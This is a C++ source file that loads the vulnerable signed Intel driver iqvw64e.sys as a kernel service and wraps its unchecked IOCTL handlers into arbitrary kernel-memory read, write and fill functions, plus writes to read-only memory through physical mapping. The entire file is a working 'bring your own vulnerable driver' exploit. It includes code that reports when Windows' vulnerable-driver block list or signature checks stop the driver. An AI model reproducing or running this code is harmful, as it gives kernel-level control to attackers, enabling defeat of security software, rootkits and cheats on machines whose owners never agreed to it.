#include "platform/bridge_driver.hpp"

#include "../diag/log.hpp"
#include "../text.hpp"

#include <windows.h>
#include <winerror.h>
#include <winsvc.h>

#include <cstring>
#include <string>
#include <vector>

namespace karto::platform {
namespace {

// iqvw64e.sys IOCTL dispatch codes. The vulnerability is case 0x33: the
// handler copies "length" bytes from "source" to "destination" without ever
// probing the addresses, so both a kernel-mode write and a kernel-mode read
// are available to any user-mode caller that can open the device.
constexpr std::uint32_t kBridgeIoctl = 0x80862007u;
constexpr std::uint64_t kCaseReadWriteMemory = 0x33u;
constexpr std::uint64_t kCaseFillMemory = 0x30u;
constexpr std::uint64_t kCaseTranslatePhysical = 0x25u;
constexpr std::uint64_t kCaseMapIoSpace = 0x19u;
constexpr std::uint64_t kCaseUnmapIoSpace = 0x1Au;

// The device node appears asynchronously after the service reports started.
constexpr int kDeviceOpenAttempts = 50;
constexpr unsigned long kDeviceOpenDelayMs = 100;

struct CopyMemoryRequest {
    std::uint64_t case_number;
    std::uint64_t reserved;
    std::uint64_t source;
    std::uint64_t destination;
    std::uint64_t length;
};

struct FillMemoryRequest {
    std::uint64_t case_number;
    std::uint64_t reserved1;
    std::uint32_t value;
    std::uint32_t reserved2;
    std::uint64_t destination;
    std::uint64_t length;
};

struct TranslatePhysicalRequest {
    std::uint64_t case_number;
    std::uint64_t reserved;
    std::uint64_t return_physical_address;
    std::uint64_t address_to_translate;
};

struct MapIoSpaceRequest {
    std::uint64_t case_number;
    std::uint64_t reserved;
    std::uint64_t return_value;
    std::uint64_t return_virtual_address;
    std::uint64_t physical_address_to_map;
    std::uint32_t size;
};

struct UnmapIoSpaceRequest {
    std::uint64_t case_number;
    std::uint64_t reserved1;
    std::uint64_t reserved2;
    std::uint64_t virtual_address;
    std::uint32_t number_of_bytes;
};

#ifndef ERROR_SERVICE_ALREADY_EXISTS
#define ERROR_SERVICE_ALREADY_EXISTS 1073L
#endif

} // namespace

BridgeDriver::ScHandle::~ScHandle() {
    if (handle != nullptr) {
        CloseServiceHandle(static_cast<SC_HANDLE>(handle));
        handle = nullptr;
    }
}

void BridgeDriver::ScHandle::reset(void* value) {
    if (handle != nullptr && handle != value) {
        CloseServiceHandle(static_cast<SC_HANDLE>(handle));
    }
    handle = value;
}

const wchar_t* BridgeDriver::service_name() {
    return L"iqvw64e";
}

const wchar_t* BridgeDriver::device_name() {
    // iqvw64e.sys creates \Device\Nal and links it as \DosDevices\Nal.
    return L"\\\\.\\Nal";
}

const wchar_t* BridgeDriver::default_file_name() {
    return L"iqvw64e.sys";
}

BridgeDriver::~BridgeDriver() {
    unload();
}

bool BridgeDriver::control(std::uint32_t code, void* request, std::size_t size) const {
    if (device_ == nullptr || device_ == INVALID_HANDLE_VALUE) {
        return false;
    }

    unsigned long returned = 0;
    if (DeviceIoControl(device_, code, request, static_cast<unsigned long>(size), nullptr, 0, &returned, nullptr) ==
        0) {
        diag::warning(L"IOCTL 0x%08X failed: %ls", code, diag::describe_last_error().c_str());
        return false;
    }
    return true;
}

bool BridgeDriver::load(const std::wstring& image_path, std::string& error) {
    const unsigned long attributes = GetFileAttributesW(image_path.c_str());
    if (attributes == INVALID_FILE_ATTRIBUTES) {
        error = "the vendored iqvw64e.sys could not be found (vendor/iqvw64e.sys)";
        diag::error(L"%ls: %ls", text::to_wide(error).c_str(), diag::describe_last_error().c_str());
        return false;
    }
    if ((attributes & FILE_ATTRIBUTE_DIRECTORY) != 0) {
        error = "the vendored iqvw64e.sys path is a directory";
        return false;
    }

    unload(); // idempotent: never leak a previous registration

    scm_.reset(OpenSCManagerW(nullptr, SERVICES_ACTIVE_DATABASEW, SC_MANAGER_CREATE_SERVICE | SC_MANAGER_CONNECT));
    if (scm_.handle == nullptr) {
        error = "OpenSCManager failed";
        diag::error(L"OpenSCManagerW failed: %ls", diag::describe_last_error().c_str());
        if (GetLastError() == ERROR_ACCESS_DENIED) {
            diag::error(L"registering a kernel driver service requires administrator rights.");
        }
        return false;
    }

    service_.reset(CreateServiceW(static_cast<SC_HANDLE>(scm_.handle),
                                  service_name(),
                                  L"Kartographer kernel bridge (iqvw64e)",
                                  SERVICE_ALL_ACCESS,
                                  SERVICE_KERNEL_DRIVER,
                                  SERVICE_DEMAND_START,
                                  SERVICE_ERROR_IGNORE,
                                  image_path.c_str(),
                                  nullptr,
                                  nullptr,
                                  nullptr,
                                  nullptr,
                                  nullptr));
    if (service_.handle != nullptr) {
        owns_service_ = true;
        diag::debug(L"registered service %ls for %ls", service_name(), image_path.c_str());
    } else {
        const unsigned long create_error = GetLastError();
        if (create_error != ERROR_SERVICE_ALREADY_EXISTS) {
            error = "CreateService failed for the kernel bridge driver";
            diag::error(L"CreateServiceW(%ls) failed: %ls", service_name(),
                        diag::describe_last_error(create_error).c_str());
            return false;
        }

        diag::warning(L"service %ls already exists, reusing the existing registration.", service_name());
        service_.reset(OpenServiceW(static_cast<SC_HANDLE>(scm_.handle), service_name(), SERVICE_ALL_ACCESS));
        if (service_.handle == nullptr) {
            error = "OpenService failed for the kernel bridge driver";
            diag::error(L"OpenServiceW(%ls) failed: %ls", service_name(), diag::describe_last_error().c_str());
            return false;
        }
    }

    SERVICE_STATUS_PROCESS status = {};
    unsigned long needed = 0;
    const bool query_ok = QueryServiceStatusEx(static_cast<SC_HANDLE>(service_.handle),
                                               SC_STATUS_PROCESS_INFO,
                                               reinterpret_cast<unsigned char*>(&status),
                                               sizeof(status),
                                               &needed) != 0;

    if (query_ok && status.dwCurrentState == SERVICE_RUNNING) {
        diag::debug(L"service %ls was already running.", service_name());
    } else if (StartServiceW(static_cast<SC_HANDLE>(service_.handle), 0, nullptr) == 0) {
        const unsigned long start_error = GetLastError();
        if (start_error != ERROR_SERVICE_ALREADY_RUNNING) {
            error = "the kernel bridge driver could not be started";
            diag::error(L"StartServiceW(%ls) failed: %ls", service_name(),
                        diag::describe_last_error(start_error).c_str());

            switch (start_error) {
            case ERROR_SERVICE_DISABLED:
                diag::error(L"the service is disabled: a driver block list (ELAM / HVCI / Microsoft Vulnerable "
                            L"Driver Blocklist) is refusing iqvw64e.sys.");
                break;
            case 577: // ERROR_INVALID_IMAGE_HASH
                diag::error(L"the driver image failed signature verification (error 577).");
                diag::error(L"expected for a signed Intel driver that a block list policy rejects.");
                break;
            case ERROR_FILE_NOT_FOUND:
                diag::error(L"the image path recorded for the service no longer exists on disk.");
                break;
            default:
                break;
            }

            // A newly registered service that never started must not linger.
            unload();
            return false;
        }
        diag::debug(L"service %ls was already running.", service_name());
    }

    for (int attempt = 0; attempt < kDeviceOpenAttempts; ++attempt) {
        device_ = CreateFileW(device_name(),
                              GENERIC_READ | GENERIC_WRITE,
                              FILE_SHARE_READ | FILE_SHARE_WRITE,
                              nullptr,
                              OPEN_EXISTING,
                              FILE_ATTRIBUTE_NORMAL,
                              nullptr);
        if (device_ != nullptr && device_ != INVALID_HANDLE_VALUE) {
            diag::info(L"kernel read/write primitive available through %ls.", device_name());
            return true;
        }
        device_ = nullptr;
        Sleep(kDeviceOpenDelayMs);
    }

    error = "could not open the bridge device after the driver started";
    diag::error(L"CreateFileW(%ls) failed: %ls", device_name(), diag::describe_last_error().c_str());
    unload(); // the driver is running but unusable: leave nothing behind
    return false;
}

void BridgeDriver::unload() {
    if (device_ != nullptr && device_ != INVALID_HANDLE_VALUE) {
        CloseHandle(device_);
        device_ = nullptr;
    }

    if (service_.handle != nullptr) {
        if (owns_service_) {
            SERVICE_STATUS status = {};
            if (ControlService(static_cast<SC_HANDLE>(service_.handle), SERVICE_CONTROL_STOP, &status) == 0) {
                const unsigned long stop_error = GetLastError();
                if (stop_error != ERROR_SERVICE_NOT_ACTIVE) {
                    diag::warning(L"ControlService(stop, %ls) failed: %ls", service_name(),
                                  diag::describe_last_error(stop_error).c_str());
                }
            }
            if (DeleteService(static_cast<SC_HANDLE>(service_.handle)) == 0) {
                const unsigned long delete_error = GetLastError();
                if (delete_error != ERROR_SERVICE_MARKED_FOR_DELETE) {
                    diag::warning(L"DeleteService(%ls) failed: %ls", service_name(),
                                  diag::describe_last_error(delete_error).c_str());
                }
            }
        }
        service_.reset(nullptr);
    }

    scm_.reset(nullptr);
    owns_service_ = false;
}

bool BridgeDriver::is_loaded() const {
    return device_ != nullptr && device_ != INVALID_HANDLE_VALUE;
}

bool BridgeDriver::read(std::uint64_t address, void* buffer, std::size_t size) {
    if (address == 0 || buffer == nullptr || size == 0) {
        return false;
    }

    CopyMemoryRequest request = {};
    request.case_number = kCaseReadWriteMemory;
    request.destination = reinterpret_cast<std::uint64_t>(buffer);
    request.source = address;
    request.length = size;
    return control(kBridgeIoctl, &request, sizeof(request));
}

bool BridgeDriver::write(std::uint64_t address, const void* buffer, std::size_t size) {
    if (address == 0 || buffer == nullptr || size == 0) {
        return false;
    }

    CopyMemoryRequest request = {};
    request.case_number = kCaseReadWriteMemory;
    request.destination = address;
    request.source = reinterpret_cast<std::uint64_t>(buffer);
    request.length = size;
    return control(kBridgeIoctl, &request, sizeof(request));
}

bool BridgeDriver::write_readonly(std::uint64_t address, const void* buffer, std::size_t size) {
    if (address == 0 || buffer == nullptr || size == 0) {
        return false;
    }

    std::uint64_t physical_address = 0;
    if (!translate_physical(address, physical_address)) {
        diag::error(L"cannot translate kernel address 0x%016llX to a physical address.",
                    static_cast<unsigned long long>(address));
        return false;
    }

    const std::uint64_t mapped = map_io_space(physical_address, size);
    if (mapped == 0) {
        diag::error(L"MmMapIoSpace failed for physical address 0x%016llX.",
                    static_cast<unsigned long long>(physical_address));
        return false;
    }

    const bool written = write(mapped, buffer, size);
    if (!unmap_io_space(mapped, size)) {
        diag::warning(L"MmUnmapIoSpace failed for the mapping at 0x%016llX.",
                      static_cast<unsigned long long>(mapped));
    }
    return written;
}

bool BridgeDriver::fill(std::uint64_t address, std::uint8_t value, std::size_t size) {
    if (address == 0 || size == 0) {
        return false;
    }

    FillMemoryRequest request = {};
    request.case_number = kCaseFillMemory;
    request.destination = address;
    request.value = value;
    request.length = size;
    return control(kBridgeIoctl, &request, sizeof(request));
}

bool BridgeDriver::translate_physical(std::uint64_t virtual_address, std::uint64_t& physical_address) {
    physical_address = 0;

    TranslatePhysicalRequest request = {};
    request.case_number = kCaseTranslatePhysical;
    request.address_to_translate = virtual_address;
    if (!control(kBridgeIoctl, &request, sizeof(request))) {
        return false;
    }

    physical_address = request.return_physical_address;
    return physical_address != 0;
}

std::uint64_t BridgeDriver::map_io_space(std::uint64_t physical_address, std::size_t size) {
    MapIoSpaceRequest request = {};
    request.case_number = kCaseMapIoSpace;
    request.physical_address_to_map = physical_address;
    request.size = static_cast<std::uint32_t>(size);
    if (!control(kBridgeIoctl, &request, sizeof(request))) {
        return 0;
    }
    return request.return_virtual_address;
}

bool BridgeDriver::unmap_io_space(std::uint64_t virtual_address, std::size_t size) {
    UnmapIoSpaceRequest request = {};
    request.case_number = kCaseUnmapIoSpace;
    request.virtual_address = virtual_address;
    request.number_of_bytes = static_cast<std::uint32_t>(size);
    return control(kBridgeIoctl, &request, sizeof(request));
}

} // namespace karto::platform